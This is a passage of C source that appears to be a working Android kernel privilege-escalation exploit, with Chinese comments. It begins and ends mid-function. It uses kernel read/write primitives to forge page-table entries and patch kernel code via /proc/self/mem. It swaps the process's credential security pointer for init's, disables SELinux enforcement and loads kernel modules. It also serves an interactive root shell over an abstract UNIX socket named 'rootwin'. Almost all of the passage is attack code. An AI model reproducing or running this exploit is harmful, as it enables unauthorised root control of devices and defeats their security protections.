                      uint64_t _fda = 0; br_kread(_fdt + 8, &_fda, 8);
                      printf("FINM cf2 max_fds=%u fdarray=%#llx\n", _nf, (unsigned long long)_fda); fflush(stdout);
                      for (uint32_t _fd = 0; _fd < 32 && _fd < _nf && _fda; _fd++) {
                        uint64_t _fp = 0; br_kread(_fda + (uint64_t)_fd * 8, &_fp, 8);
                        if (!_fp) continue;
                        uint64_t _fo = 0; br_kread(_fp + 0x28, &_fo, 8);
                        printf("FINM cf2 fd[%u] file=%#llx f_op=%#llx\n", _fd, (unsigned long long)_fp, (unsigned long long)_fo); fflush(stdout);
                        if (_fo && (_fo < 0xffffff8008081000ULL + g_sel_slide || _fo >= 0xffffffc000000000ULL)) {
                          for (int _o = 0; _o < 0x90; _o += 8) { uint64_t _w = 0; br_kread(_fo + (uint64_t)_o, &_w, 8);
                            printf("FINM cf2 fops[%u]+%#x=%#llx\n", _fd, _o, (unsigned long long)_w); fflush(stdout); }
                        }
                      }
                    }
                  }
                  uint64_t uva = ((uint64_t)g_ko) & ~0xFFFULL;
                  if (getenv("KS_CF2EXEC")) { uva = ((uint64_t)(uintptr_t)&main) & ~0xFFFULL;
                    printf("FINM cf2 exec uva=%#llx (main page)\n", (unsigned long long)uva); fflush(stdout); }
                  uint64_t e0 = 0, e1 = 0, ptu = 0;
                  br_kread(pgd + ((uva >> 30) & 0x1FF) * 8, &e0, 8);
                  printf("FINM cf2 uva=%#llx e0=%#llx\n", (unsigned long long)uva, (unsigned long long)e0); fflush(stdout);
                  if ((e0 & 3) == 3) {
                    uint64_t g1b = 0; br_bid_k(0xffffff8009d018b0ULL + g_sel_slide, 4, &g1b);
                    uint64_t t1 = (e0 & 0x0000FFFFFFFFF000ULL) + 0xffffffc000000000ULL - g1b;
                    br_kread(t1 + ((uva >> 21) & 0x1FF) * 8, &e1, 8);
                    printf("FINM cf2 e1=%#llx\n", (unsigned long long)e1); fflush(stdout);
                    if ((e1 & 3) == 3) {
                      uint64_t t2 = (e1 & 0x0000FFFFFFFFF000ULL) + 0xffffffc000000000ULL - g1b;
                      uint64_t pta = t2 + ((uva >> 12) & 0x1FF) * 8;
                      br_kread(pta, &ptu, 8);
                      printf("FINM cf2 pte_addr=%#llx pte=%#llx\n", (unsigned long long)pta, (unsigned long long)ptu); fflush(stdout);
                      uint64_t pvt = 0xffffff80081f8888ULL + g_sel_slide;
                      uint64_t tpte = 0;
                      pgwalk_pte(pvt, g1b, &tpte);
                      uint64_t tphys = (tpte & 0x0000FFFFFFFFF000ULL) + ((pvt & 0x1FFFFFULL) & ~0xFFFULL);
                      { int mpr0 = getenv("KS_CF2EXEC") ? 0 : mprotect((void *)(uva & ~0xFFFULL), 0x1000, PROT_READ | PROT_EXEC);
                        printf("FINM cf2 mprotect0(PROT_EXEC on normal page) ret=%d errno=%d\n", mpr0, errno); fflush(stdout); }
                      uint64_t np = (ptu & ~0x0000FFFFFFFFF000ULL) | tphys;
                      np &= ~(1ULL << 54);
                      if (getenv("KS_CF2EXEC")) { np &= ~(1ULL << 7); printf("FINM cf2 make PTE writable (clear bit7)\n"); fflush(stdout); }
                      int wr = br_kwrite(pta, &np, 8);
                      printf("FINM cf2 pte set -> %d newpte=%#llx tphys=%#llx\n", wr, (unsigned long long)np, (unsigned long long)tphys); fflush(stdout);
                      if (getenv("KS_ML2")) { uint64_t _h=0,_hp=0,_nn=0,_np2=0;
                        int _r1=br_kread(g_sel,&_h,8); int _r2=br_kread(g_sel+8,&_hp,8);
                        int _r3=br_kread(g_uhid_slot+0x18,&_nn,8); int _r4=br_kread(g_uhid_slot+0x20,&_np2,8);
                        printf("FINM ml2 head=%#llx(r=%d) headprev=%#llx(r=%d) node=%#llx(r=%d) nodeprev=%#llx(r=%d) sel=%#llx\n",
                               (unsigned long long)_h,_r1,(unsigned long long)_hp,_r2,(unsigned long long)_nn,_r3,(unsigned long long)_np2,_r4,(unsigned long long)g_sel); fflush(stdout); }
                      if (wr == 8) {
                        uint32_t nop = 0xd503201f;
                        { int mfd = (g_memfd_early >= 0) ? g_memfd_early : open("/proc/self/mem", O_RDWR);
                          if (mfd >= 0) { printf("FINM cf2 mem open ok fd=%d\n", mfd); fflush(stdout);
                            { char lb[128]; memset(lb,0,sizeof lb); char lp[32]; snprintf(lp,sizeof lp,"/proc/self/fd/%d",mfd);
                              ssize_t rl = readlink(lp, lb, sizeof lb - 1); printf("FINM cf2 memfd link='%s' rl=%zd stat=%d\n", lb, rl, (int)({struct stat st; fstat(mfd,&st); st.st_mode; })); fflush(stdout); }
                            off_t _l6 = 0; (void)_l6;
                            if (getenv("KS_CF2FLUSH2") && wr == 8) {
                              if (getenv("KS_TRAPFAIL") && !getenv("KS_NOPOLL") && !getenv("KS_POLLEARLY") && !getenv("KS_TRAPSELF")) { pthread_t _tt; pthread_create(&_tt, NULL, trap_poll_thread, NULL); }
                              uint64_t _qp[6] = {0xffffff8008a4b000ULL, 0xffffff8008a6d000ULL, 0xffffff8008a8f000ULL,
                                                 0xffffff8008461000ULL, 0xffffff8008202000ULL, 0xffffff80083b6000ULL};
                              uint32_t _wds[6] = {0x17ffff3cU, 0xa9054ff4U, 0x91159c42U, 0x6b15031fU, 0xf104011fU, 0x9274cd29U};
                              if (getenv("KS_TRAPFIRST")) { uint64_t _tq = _qp[5]; uint32_t _tw = _wds[5];
                                for (int _k = 5; _k > 0; _k--) { _qp[_k] = _qp[_k-1]; _wds[_k] = _wds[_k-1]; }
                                _qp[0] = _tq; _wds[0] = _tw; }
                              for (int _qi = 0; _qi < 6; _qi++) {
                                printf("FINM cf2 f2[%d] a pgwalk pv=%#llx\n", _qi, (unsigned long long)(_qp[_qi] + g_sel_slide)); fflush(stdout);
                                if (getenv("KS_TRAPFAIL") && getenv("KS_TRAPSELF") && _qi == 0) { int _trr = br_kread((uint64_t)g_uhid_slot + 0x10, &g_tr_init, 8); g_tr_init_ok = (_trr == 8); printf("FINM trap init=%#llx r=%d\n", (unsigned long long)g_tr_init, _trr); fflush(stdout); snap_ev("trapinit"); snap_own(); }
                                uint64_t _pv2 = _qp[_qi] + g_sel_slide, _t2 = 0;
                                pgwalk_pte(_pv2, g1b, &_t2);
                                uint64_t _tph2 = (_t2 & 0x0000FFFFFFFFF000ULL) + ((_pv2 & 0x1FFFFFULL) & ~0xFFFULL);
                                printf("FINM cf2 f2[%d] b t2=%#llx tph=%#llx\n", _qi, (unsigned long long)_t2, (unsigned long long)_tph2); fflush(stdout);
                                uint64_t _np2 = (np & ~0x0000FFFFFFFFF000ULL) | _tph2;
                                int _wq = br_kwrite(pta, &_np2, 8);
                                printf("FINM cf2 f2[%d] c set=%d np2=%#llx\n", _qi, _wq, (unsigned long long)_np2); fflush(stdout);
                                uint32_t _wd = _wds[_qi];
                                off_t _l2 = lseek(g_memfd_early, (off_t)(uva + (_pv2 & 0xFFFULL)), SEEK_SET);
                                printf("FINM cf2 f2[%d] d lseek=%lld\n", _qi, (long long)_l2); fflush(stdout);
                                printf("FINM f2pre\n"); fflush(stdout); fsync(1); if (getenv("KS_PARWATCH")) { pthread_t _wt0; if (pthread_create(&_wt0, NULL, trap_watch_fn, NULL) == 0) { printf("FINM trapwatch on\n"); fflush(stdout); } }
                                snap_ev("f2pre"); if (_qi == 0) { snap_func(); snap_own(); snap_fds("f2pre"); }
                                if (getenv("KS_PARDBG")) { printf("FINM postpre\n"); fflush(stdout); }
                                if (getenv("KS_TRAPFAIL")) { g_trap_arm = 1; if (!getenv("KS_TRAPSELF")) usleep(1000); }
                                if (getenv("KS_PARDBG")) { printf("FINM postusleep\n"); fflush(stdout); }
                                ssize_t _w2q = -1;
                                if (getenv("KS_ALLCORES") && getenv("KS_PARALLEL") && getenv("KS_TRAPSELF")) {
                                  if (getenv("KS_PARWATCH")) { pthread_t _wt; if (pthread_create(&_wt, NULL, trap_watch_fn, NULL) == 0) { printf("FINM trapwatch on\n"); fflush(stdout); } }
                                  off_t _poff = (off_t)(uva + (_pv2 & 0xFFFULL));
                                  for (int _cpu = 0; _cpu < 8; _cpu++) { g_f2par[_cpu].cpu = _cpu; g_f2par[_cpu].fd = g_memfd_early; g_f2par[_cpu].off = _poff; g_f2par[_cpu].wd = _wd; g_f2par[_cpu].res = -1; }
                                  pthread_t _pth[7];
                                  for (int _cpu = 1; _cpu < 8; _cpu++) { int _cr = pthread_create(&_pth[_cpu-1], NULL, f2par_fn, &g_f2par[_cpu]); if (getenv("KS_PARDBG")) { printf("FINM f2par cr cpu=%d r=%d\n", _cpu, _cr); fflush(stdout); } }
                                  f2par_fn(&g_f2par[0]);
                                  for (int _cpu = 1; _cpu < 8; _cpu++) pthread_join(_pth[_cpu-1], NULL);
                                  _w2q = g_f2par[0].res;
                                  printf("FINM f2par res:", 0); { int _pc2 = 0; for (int _c = 0; _c < 8; _c++) { printf(" c%d=%zd", _c, g_f2par[_c].res); _pc2++; } printf("\n"); } fflush(stdout);
                                  { cpu_set_t _cs; CPU_ZERO(&_cs); CPU_SET(0, &_cs); sched_setaffinity(0, sizeof(_cs), &_cs); }
                                } else if (getenv("KS_FASTFLUSH") && getenv("KS_ALLCORES")) {
                                  if (getenv("KS_PARWATCH")) { pthread_t _wt; if (pthread_create(&_wt, NULL, trap_watch_fn, NULL) == 0) { printf("FINM trapwatch on\n"); fflush(stdout); } }
                                  off_t _foff = (off_t)(uva + (_pv2 & 0xFFFULL));
                                  if (getenv("KS_PARDBG")) { printf("FINM fastflush start\n"); fflush(stdout); fsync(1); }
                                  for (int _cpu = 0; _cpu < 8; _cpu++) {
                                    cpu_set_t _cs; CPU_ZERO(&_cs); CPU_SET(_cpu, &_cs);
                                    sched_setaffinity(0, sizeof(_cs), &_cs);
                                    if (getenv("KS_PARDBG")) { printf("FINM fastflush cpu=%d pre\n", _cpu); fflush(stdout); fsync(1); } snap_ev("ff-pre"); if (_cpu == 0) { snap_own(); snap_fds("ff-pre"); }
                                    _w2q = pwrite(g_memfd_early, &_wd, 4, _foff);
                                    if (getenv("KS_PARDBG")) { printf("FINM fastflush cpu=%d r=%zd errno=%d\n", _cpu, _w2q, errno); fflush(stdout); fsync(1); } snap_ev("ff-post");
                                  }
                                  printf("FINM fastflush done\n"); fflush(stdout);
                                  { cpu_set_t _cs; CPU_ZERO(&_cs); CPU_SET(0, &_cs); sched_setaffinity(0, sizeof(_cs), &_cs); }
                                } else if (getenv("KS_ALLCORES")) {
                                  for (int _cpu = 0; _cpu < 8; _cpu++) {
                                    cpu_set_t _cs; CPU_ZERO(&_cs); CPU_SET(_cpu, &_cs);
                                    printf("FINM f2aff cpu=%d\n", _cpu); fflush(stdout);
                                    sched_setaffinity(0, sizeof(_cs), &_cs);
                                    printf("FINM f2all cpu=%d\n", _cpu); fflush(stdout);
                                    lseek(g_memfd_early, (off_t)(uva + (_pv2 & 0xFFFULL)), SEEK_SET);
                                    _w2q = write(g_memfd_early, &_wd, 4);
                                  }
                                  { cpu_set_t _cs; CPU_ZERO(&_cs); CPU_SET(0, &_cs); sched_setaffinity(0, sizeof(_cs), &_cs); }
                                } else {
                                  _w2q = write(g_memfd_early, &_wd, 4);
                                }
                                if (getenv("KS_TRAPFAIL")) g_trap_arm = 0;
                                if (getenv("KS_TRAPFAIL") && getenv("KS_TRAPSELF")) { uint64_t _tv = 0; int _tr2 = br_kread((uint64_t)g_uhid_slot + 0x10, &_tv, 8); if (_tr2 == 8 && g_tr_init_ok && _tv != g_tr_init) { printf("TRAPFAIL addr=%#llx init=%#llx\n", (unsigned long long)_tv, (unsigned long long)g_tr_init); fflush(stdout); } }
                                printf("FINM cf2 flush2[%d] pv=%#llx tph=%#llx set=%d lseek=%lld wr=%zd errno=%d\n",
                                       _qi, (unsigned long long)_pv2, (unsigned long long)_tph2, _wq, (long long)_l2, _w2q, errno); fflush(stdout);
                              }
                              { int _wq = br_kwrite(pta, &np, 8); printf("FINM cf2 flush2 reforge=%d\n", _wq); fflush(stdout); }
                            }
                            off_t _ls = -1; int _le = 0; ssize_t pw = -1; int _we = 0;
                            if (!getenv("KS_CF2PVW")) {
                              errno = 0; _ls = lseek(mfd, (off_t)(uva + (pvt & 0xFFFULL)), SEEK_SET); _le = errno;
                              printf("FINM cf2 lseek done ret=%lld errno=%d\n", (long long)_ls, _le); fflush(stdout);
                              errno = 0; pw = write(mfd, &nop, 4); _we = errno;
                              printf("FINM cf2 /proc/self/mem lseek=%lld errno=%d write ret=%zd errno=%d\n", (long long)_ls, _le, pw, _we); fflush(stdout);
                            }
                            if (getenv("KS_CF2PVW")) { struct iovec _li, _ri; _li.iov_base = &nop; _li.iov_len = 4;
                              _ri.iov_base = (void *)(uintptr_t)(uva + (pvt & 0xFFFULL)); _ri.iov_len = 4;
                              errno = 0; ssize_t _pv = process_vm_writev(getpid(), &_li, 1, &_ri, 1, 0);
                              printf("FINM cf2 process_vm_writev ret=%zd errno=%d\n", _pv, errno); fflush(stdout); }
                            if (mfd != g_memfd_early) close(mfd); }
                          else printf("FINM cf2 open /proc/self/mem fail errno=%d\n", errno); fflush(stdout); }
                        if (!getenv("KS_CF2EXEC")) {
                          memcpy((void *)uva, &nop, 4);
                          uint32_t back = 0; memcpy(&back, (void *)uva, 4);
                          printf("FINM cf2 user-write ok, readback=%#x\n", back); fflush(stdout);
                        }
                        printf("FINM cf2 sweep start\n"); fflush(stdout);
                        if (!getenv("KS_NOSWEEP")) {
                        /* I-cache pressure: run lots of distinct kernel code via syscalls (no JIT) */
                        { char buf[4096];
                          for (int r = 0; r < 300; r++) {
                            if (r < 3 || (r % 50) == 0) { printf("FINM sweep r=%d\n", r); fflush(stdout); }
                            int fd = open("/proc/self/status", O_RDONLY);
                            if (fd >= 0) { ssize_t rr = read(fd, buf, sizeof buf); (void)rr; close(fd); }
                            fd = open("/proc/self/maps", O_RDONLY);
                            if (fd >= 0) { ssize_t rr = read(fd, buf, sizeof buf); (void)rr; close(fd); }
                            fd = open("/proc/self/stat", O_RDONLY);
                            if (fd >= 0) { ssize_t rr = read(fd, buf, sizeof buf); (void)rr; close(fd); }
                          } }
                        printf("FINM cf2 syscall sweep done\n"); fflush(stdout);
                        { unsigned char *big = malloc(1 << 20);
                          if (big) { for (int i = 0; i < (1 << 20); i++) big[i] = (unsigned char)(i * 13 + 7);
                            for (int r = 0; r < 4; r++) for (int i = 0; i < (1 << 20); i++) big[i] ^= (unsigned char)(i + r);
                            free(big); } }
                        }
                        printf("FINM cf2 evict sweep done\n"); fflush(stdout);
                      }
                    }
                  }
                }
              }
              if (getenv("KS_INITMOD") && g_perm_ok && g_ko) { printf("FINM about to insmod\n"); fflush(stdout); errno = 0; long ir = syscall(SYS_init_module, g_ko, g_ko_size, "");
                printf("FINM insmod-after-perm ret=%ld errno=%d\n", ir, errno); fflush(stdout); }
              printf("FINM after-w2 getuid=%d euid=%d\n", getuid(), geteuid()); fflush(stdout); maybe_readlast();
              if (getenv("KS_MLRESTORE") && g_ms_have && (g_ms_next>>48)==0xffff && (g_ms_prev>>48)==0xffff) {
                int _r1 = br_kwrite(g_sel, &g_ms_next, 8); int _r2 = br_kwrite(g_sel + 8, &g_ms_prev, 8);
                printf("FINM mlrestore next=%d prev=%d\n", _r1, _r2); fflush(stdout); }
              if (getenv("KS_DUMPMOD") && getuid() == 0) {
                const char *mns[] = {"/vendor/lib/modules/fpsgo.ko", "/vendor/lib/modules/kheaders.ko", "/vendor/lib/modules/met.ko"};
                for (int _mi = 0; _mi < 3; _mi++) {
                  int _sf = open(mns[_mi], O_RDONLY);
                  if (_sf < 0) { printf("FINM mod open fail %s errno=%d\n", mns[_mi], errno); fflush(stdout); continue; }
                  const char *_bn = strrchr(mns[_mi], '/');
                  char _dst[128]; snprintf(_dst, sizeof _dst, "/data/local/tmp/mod_%s", _bn ? _bn + 1 : "x.ko");
                  int _df = open(_dst, O_WRONLY|O_CREAT|O_TRUNC, 0644);
                  if (_df < 0) { printf("FINM mod dst fail %s errno=%d\n", _dst, errno); fflush(stdout); close(_sf); continue; }
                  char _b[65536]; ssize_t _n; long long _tot = 0;
                  while ((_n = read(_sf, _b, sizeof _b)) > 0) { ssize_t _w = write(_df, _b, (size_t)_n); if (_w != _n) break; _tot += _n; }
                  printf("FINM mod copy %s -> %s bytes=%lld errno=%d\n", mns[_mi], _dst, _tot, errno); fflush(stdout);
                  close(_sf); close(_df);
                }
              }
              if (getenv("KS_ROOTONLY")) { printf("FINM rootonly: uid=%d, serving @rootwin\n", getuid()); fflush(stdout);
                { int ls = socket(AF_UNIX, SOCK_STREAM, 0);
                  if (ls >= 0) { struct sockaddr_un lsa; memset(&lsa, 0, sizeof lsa);
                    lsa.sun_family = AF_UNIX; lsa.sun_path[0] = 0;
                    strncpy(lsa.sun_path + 1, "rootwin", sizeof(lsa.sun_path) - 2);
                    socklen_t lsl = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + 7);
                    if (bind(ls, (struct sockaddr *)&lsa, lsl) == 0 && listen(ls, 8) == 0) {
                      printf("FINM @rootwin listening\n"); fflush(stdout);
                      dprintf(1, "FINM client: forking\n");
                      { int cp = (int)fork();
                        dprintf(1, "FINM client: fork ret=%d\n", cp);
                        if (cp == 0) {
                        dprintf(1, "FINM client: child start\n");
                        int cs = socket(AF_UNIX, SOCK_STREAM, 0);
                        if (cs >= 0) { struct sockaddr_un csa; memset(&csa, 0, sizeof csa);
                          csa.sun_family = AF_UNIX; csa.sun_path[0] = 0;
                          strncpy(csa.sun_path + 1, "rootwin", sizeof(csa.sun_path) - 2);
                          socklen_t csl = (socklen_t)(offsetof(struct sockaddr_un, sun_path) + 1 + 7);
                          int cok = -1;
                          for (int ct = 0; ct < 30; ct++) { if (connect(cs, (struct sockaddr *)&csa, csl) == 0) { cok = 0; break; } usleep(100000); }
                          if (cok == 0) {
                            dprintf(1, "FINM client: connect ok\n");
                            dprintf(cs, "id; echo ROOTWIN-OK\n"); shutdown(cs, SHUT_WR);
                            char rb[512]; ssize_t rn;
                            while ((rn = read(cs, rb, sizeof rb)) > 0) { write(1, rb, (size_t)rn); }
                            dprintf(1, "\nFINM rootwin-client done\n");
                          } else { dprintf(1, "FINM rootwin-client connect fail errno=%d\n", errno); }
                        }
                        _exit(0);
                        } }
                      for (;;) { int c = accept(ls, NULL, NULL);
                        if (c < 0) { if (errno == EINTR) continue; break; }
                        if (fork() == 0) { dup2(c,0); dup2(c,1); dup2(c,2); if (c > 2) close(c);
                          execl("/system/bin/sh", "sh", "-i", (char *)NULL); _exit(127); }
                        close(c); }
                    } } }
                for (;;) __asm__ __volatile__("yield" ::: "memory"); }
              if (getenv("KS_FINIT") && g_ko_fd >= 0) { errno = 0; long fr = syscall(SYS_finit_module, g_ko_fd, "", 0);
                printf("FINM finit_module ret=%ld errno=%d\n", fr, errno); fflush(stdout); }
              if (getenv("KS_INITEST2")) { unsigned char jb[8] = {0x7f,'E','L','F',2,1,1,0};
                errno = 0; long jr = syscall(SYS_init_module, jb, 8, "");
                printf("FINM initest2(bogus) ret=%ld errno=%d\n", jr, errno); fflush(stdout); }
              int w3 = -1;
              /* ★ 改：把本 cred 的 security 指针指向 PID1 的 tsec（cred 写已验证可行；tsec 写会崩） */
              { uint64_t pn = 0, pc = 0, pt = 0;
                br_bid8(it + 0x508, &pn);
                if (pn) { br_bid_ptr(pn - 0x508 + 0x638, &pc);
                  if (pc) br_bid_ptr(pc + 0x78, &pt); }
                printf("FINM pid1 tsec=%#llx (pn=%#llx pc=%#llx)\n", (unsigned long long)pt, (unsigned long long)pn, (unsigned long long)pc); fflush(stdout);
                if (getenv("KS_SIDCOMPARE")) { if (pt) { uint32_t _ps=0; int _pr=br_kread(pt+4,&_ps,4); uint32_t _os=0; int _or=tc_tsec?br_kread(tc_tsec+4,&_os,4):-1; printf("FINM sidcmp pid1sid=%u(r=%d) our_old_sid=%u(r=%d)\n", _ps,_pr,_os,_or); fflush(stdout); } }

                if (getenv("KS_WTEST")) { uint32_t zz = 0; int wt = br_kwrite(tc_cred + 0xA0, &zz, 4);
                  printf("FINM wtest(cred+0xA0)=%d\n", wt); fflush(stdout);
                  { uint64_t zz8 = 0; int wt2 = br_kwrite(tc_cred + 0x58, &zz8, 8);
                    printf("FINM wtest(cred+0x58)=%d\n", wt2); fflush(stdout); } }
                if (getenv("KS_W3SELF")) { uint64_t own = 0; br_bid_ptr(tc_cred + 0x78, &own);
                  printf("FINM own-tsec=%#llx\n", (unsigned long long)own); fflush(stdout);
                  if (own) { w3 = br_kwrite(tc_cred + 0x78, &own, 8); printf("FINM w3self=%d\n", w3); fflush(stdout); } }
                if (pt && !getenv("KS_WTEST") && !getenv("KS_W3SELF")) { printf("FINM w3-pre\n"); fflush(stdout); w3 = br_kwrite(tc_cred + 0x78, &pt, 8);
                  if (getenv("KS_SYSPIN")) { for (;;) __asm__ __volatile__("yield" ::: "memory"); }
                  printf("FINM w3-post\n"); fflush(stdout); }
              }
              printf("FINM w3(security)=%d\n", w3); fflush(stdout);
              if (getenv("KS_CAPTEST")) {
                { FILE *f = fopen("/proc/self/status", "r"); char ln[256];
                  while (f && fgets(ln, sizeof ln, f)) { if (!strncmp(ln,"Uid:",4)||!strncmp(ln,"CapEff:",7)||!strncmp(ln,"CapPrm:",7)||!strncmp(ln,"CapInh:",7)||!strncmp(ln,"CapBnd:",7)) { printf("CAPTEST %s", ln); } }
                  if (f) fclose(f); fflush(stdout); }
                { int fd = open("/proc/last_kmsg", O_RDONLY); printf("CAPTEST open last_kmsg=%d errno=%d\n", fd, errno); if (fd >= 0) { char b[64]; int rr = (int)read(fd, b, 63); printf("CAPTEST read last_kmsg=%d\n", rr); close(fd); } fflush(stdout); }
                { int fd = open("/sys/fs/pstore", O_RDONLY|O_DIRECTORY); printf("CAPTEST opendir pstore=%d errno=%d\n", fd, errno); if (fd >= 0) close(fd); fflush(stdout); }
                { int rr = chown("/data/local/tmp/captest_file", 0, 0); printf("CAPTEST chown0 r=%d errno=%d\n", rr, errno); fflush(stdout); }
                { int fd = open("/sys/fs/selinux/enforce", O_WRONLY); int e0 = errno; printf("CAPTEST open enforce=%d errno=%d\n", fd, e0); fflush(stdout); if (fd >= 0) { int rw = (int)write(fd, "0", 1); printf("CAPTEST write enforce=%d errno=%d\n", rw, errno); fflush(stdout); close(fd); } }
                { int fd = open("/proc/last_kmsg", O_RDONLY); printf("CAPTEST open2 last_kmsg=%d errno=%d\n", fd, errno); if (fd >= 0) close(fd); fflush(stdout); }
                { int rr = chown("/data/local/tmp/captest_file", 0, 0); printf("CAPTEST chown0b r=%d errno=%d\n", rr, errno); fflush(stdout); }
                if (getenv("KS_CAPPARK")) { printf("CAPTEST park tid=%d\n", (int)syscall(SYS_gettid)); fflush(stdout); for (;;) pause(); }
              }
              if (getenv("KS_EARLYPARK")) { printf("FINM earlypark\n"); fflush(stdout); for(;;) { if (geteuid()==0) { int ef=open("/sys/fs/selinux/enforce",O_WRONLY); if(ef>=0){ssize_t _w=write(ef,"0",1);(void)_w;close(ef);} } usleep(200000); } }
              if (getenv("KS_RESTORE") && g_uhid_fops_orig) { br_kwrite(g_uhid_slot, &g_uhid_fops_orig, 8); printf("FINM uhid_fops restored=%#llx\n", (unsigned long long)g_uhid_fops_orig); fflush(stdout); }
              if (g_ko) { errno = 0; long ir = syscall(SYS_init_module, g_ko, g_ko_size, "");
                printf("FINM init_module ret=%ld errno=%d\n", ir, errno); fflush(stdout); }
              { char ab[64]; memset(ab, 0, sizeof ab);
                { int afd = getenv("KS_NOATTR") ? -1 : open("/proc/self/attr/current", O_RDONLY);
                  if (afd >= 0) { ssize_t ar = read(afd, ab, sizeof(ab)-1); (void)ar; close(afd); } }
                printf("FINM attr='%s'\n", ab); fflush(stdout); }
              if (orig_bid && !getenv("KS_NORESTORE")) { uint64_t ob = g_bootid_orig_saved ? g_bootid_orig : orig_bid; br_kwrite(g_bootid_data, &ob, 8); }
              bootid_trace_slot("fin");
              printf("BOOTID-TRACE counts fast=%lu slow=%lu direct_ok=%d\n", g_bootid_fast_hits, g_bootid_slow_hits, g_bootid_direct_ok); fflush(stdout);
              if (getenv("KS_DIAG970")) { uint64_t dv1=0, dv2=0; br_kread(0xffffff800a6f7000ULL + g_sel_slide + 0x970, &dv1, 8); br_kread(0xffffff800a6f7000ULL + g_sel_slide + 0x978, &dv2, 8); printf("FINM diag970 a=%#llx b=%#llx\n", (unsigned long long)dv1, (unsigned long long)dv2); fflush(stdout); }
              if (!getenv("KS_NOWRITES")) { printf("FINM writes uid=%d caps=%d sid=%d (tsec=%#llx)\n", w1, w2, w3, (unsigned long long)tc_tsec); fflush(stdout);
              printf("FINM getuid=%d euid=%d\n", getuid(), geteuid()); fflush(stdout); maybe_readlast(); }
              { FILE *sf = (getenv("KS_NOSTATUS") ? NULL : fopen("/proc/self/status", "r")); char ln[256];
                while (sf && fgets(ln, sizeof ln, sf)) {
                  if (!strncmp(ln, "Uid:", 4) || !strncmp(ln, "Gid:", 4) || !strncmp(ln, "CapEff:", 7)) { printf("FINM status: %s", ln); fflush(stdout); } }
                if (sf) fclose(sf); }
            }
          }
        }
      }
      if (fd >= 0 && getenv("KS_NOPREAD")) { printf("BRIDGE0 keep fd (no pread)\n"); fflush(stdout); }
      if (fd >= 0 && getenv("KS_BR_WRITE")) {
        char wb[16]; memset(wb,0,sizeof wb); memcpy(wb,"ABCDEFGH",8);
        ssize_t wn = pwrite(fd, wb, 8, 0);
        printf("BRIDGE0 pwrite n=%zd errno=%d\n", wn, errno); fflush(stdout);
      } else if (fd >= 0 && !getenv("KS_NOPREAD") && !getenv("KS_BR_SEQ") && !getenv("KS_BR_RF")) {
        unsigned char bb[0x400]; memset(bb,0,sizeof bb);
        ssize_t nn = pread(fd, bb, 0x200, 0);
        printf("BRIDGE0 pread n=%zd errno=%d\n", nn, errno); fflush(stdout);
        if (nn > 0) {
          printf("BRIDGE0 cred=%#llx comm='%.14s' realcred=%#llx\n",
                 (unsigned long long)*(uint64_t*)(bb+0), (char*)(bb+0x1A0),
                 (unsigned long long)*(uint64_t*)(bb+0x1C8)); fflush(stdout);
        }
      }
    }
    if (st == 0 && getenv("KS_READ2")) {
      /* ★ 同 run 两读：stage0 trigger 后读 boot_id（= T1 的值）→ 算 T2 → 改 g_read_target */
      char rb[64]; memset(rb,0,sizeof rb);
      { FILE *rf = fopen("/proc/sys/kernel/random/boot_id","r");
        if (rf) { if (fgets(rb,sizeof rb,rf)) { char *nl=strchr(rb,'\n'); if(nl)*nl=0; } fclose(rf); } }
      printf("READ2_T1='%s'\n", rb); fflush(stdout);
      { unsigned char bb[8]={0}; int hi=0, ni=0;
        for (const char *q=rb; *q && ni<8; q++) {
          int d=-1;
          if (*q>='0'&&*q<='9') d=*q-'0';
          else if (*q>='a'&&*q<='f') d=*q-'a'+10;
          else if (*q>='A'&&*q<='F') d=*q-'A'+10;
          if (d<0) continue;
          if ((hi&1)==0) bb[ni]=(unsigned char)(d<<4);
          else { bb[ni]|=(unsigned char)d; ni++; }
          hi++;
        }
        { unsigned long long v=0; for (int k=7;k>=0;k--) v=(v<<8)|bb[k];
          printf("READ2_T1VAL=%#llx\n", v); fflush(stdout);
          if (v) { g_read_target = v + 0x2D0ULL;   /* ★ tail node → comm 地址（node-0x508+0x7D8） */
            printf("READ2_T2=%#llx\n", (unsigned long long)g_read_target); fflush(stdout); } } }
    }
    armed = 0;
    { ssize_t ww = write(g_pipe[1], "x", 1); (void)ww; }
    /* ★ 紧盯着 armed 变化（stage 1 重新 park 后立即返回）*/
    { int w3=0; while (!armed && w3 < 5000) { sched_yield(); w3++; } }
  }
  { /* ★ 提权验证：打印自己的 uid */
    printf("SELF uid=%d euid=%d gid=%d\n", getuid(), geteuid(), getgid()); fflush(stdout);
  }
  /* ★ 在读 boot_id 之前一刻再建一个 elect 线程 ⇒ 它才是 tasks.prev 的最新 */
  /* ★ 紧贴读 boot_id：先建 elect 线程（不打印），立刻读——把窗口压到最小 */
  { /* ★ 读原语验证：读 /proc/sys/kernel/random/boot_id，看是否反映 KS_READ 处的内存 */
    char buf[128]; memset(buf,0,sizeof buf);
    /* ★ 先 fopen（把 open 的路径查找从窗口里拿掉），再建 elect 线程，然后立刻 fgets */
    FILE *f = fopen("/proc/sys/kernel/random/boot_id","r");
    int made = 0;
    if (!getenv("KS_NOELECT")) {
      const char *en = getenv("KS_ELECTN");
      int ne = en ? atoi(en) : 5;
      if (ne < 1) ne = 1;
      if (ne > 200) ne = 200;
      pthread_t et2;
      for (int ei = 0; ei < ne; ei++)
        if (pthread_create(&et2, NULL, elect_thread, NULL) == 0) made++;
    }
    if (f) { if (fgets(buf,sizeof buf,f)) { char *nl=strchr(buf,'\n'); if(nl)*nl=0; } fclose(f); }
    printf("REAL_TARGET=%#llx\n", (unsigned long long)g_read_target); fflush(stdout);
    { int fd = open("/data/local/tmp/rootd.log", O_WRONLY|O_CREAT|O_APPEND, 0644);
      if (fd >= 0) { dprintf(fd, "ELECT2 made=%d pid=%d\n", made, (int)getpid()); close(fd); } }
    printf("BOOT_ID1='%s'\n", buf); fflush(stdout);
    { /* ★ 方便手动测试：直接把前 8 字节按小端解成十六进制打印 */
      char hx[8]; int j = 0, nb = 0;
      memset(hx, 0, sizeof hx);
      for (int i = 0; buf[i] && nb < 8; i++) {
        int d = -1; char ch = buf[i];
        if (ch >= '0' && ch <= '9') d = ch - '0';
        else if (ch >= 'a' && ch <= 'f') d = ch - 'a' + 10;
        else if (ch >= 'A' && ch <= 'F') d = ch - 'A' + 10;
        if (d < 0) continue;
        if ((j & 1) == 0) hx[nb] = (char)(d << 4);
        else { hx[nb] = (char)(hx[nb] | d); nb++; }
        j++;
      }
      if (nb == 8) {
        unsigned long long v = 0;
